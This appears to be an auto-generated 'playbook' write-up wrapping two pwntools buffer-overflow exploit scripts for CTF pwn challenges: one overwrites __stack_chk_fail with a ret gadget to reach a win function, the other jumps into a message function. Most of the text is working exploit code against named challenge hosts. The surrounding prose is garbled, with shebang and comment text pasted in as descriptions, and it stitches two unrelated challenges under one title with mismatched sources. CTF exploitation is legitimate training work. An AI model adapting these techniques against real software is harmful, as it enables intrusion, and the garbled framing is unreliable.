# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D47C3D9799701F73`
> Repository: nobodyisnobody/write-ups
> Original path: CakeCTF.2023/pwn/bofww/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/CakeCTF.2023/pwn/bofww/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CakeCTF.2023
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts overwrite __stack_chk_fail with ret gadget and jump to win function gotshell

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts overwrite __stack_chk_fail with ret gadget and jump to win function gotshell

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts overwrite __stack_chk_fail with ret gadget and jump to win function gotshell

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("bofww_patched")

# shortcuts
def sla(delim,line): return p.sendlineafter(delim,line)

host, port = "bofww.2023.cakectf.com", "9002"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

ret = 0x000000000040101a
# overwrite __stack_chk_fail with ret gadget and jump to win function
payload = p64(ret)
payload = payload.ljust(0x110, b'\x00')+p64(0xdeadbeef)+p64(ret)+p64(exe.sym['_Z3winv'])+p64(ret)
payload += p64(0x404050)+p64(0x100)
sla('name? ', payload)
sla('you? ', str(0))
#gotshell

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- we jump after push rbp in message to have stack aligned

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./challenge')

host, port = "mc.ax", "31944"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

# we jump after push rbp in message to have stack aligned
payload = 'A'*0x028+p64(exe.sym['message']+1)
p.sendlineafter('a: ', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `CakeCTF.2023/pwn/bofww/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/CakeCTF.2023/pwn/bofww/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/fermat/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
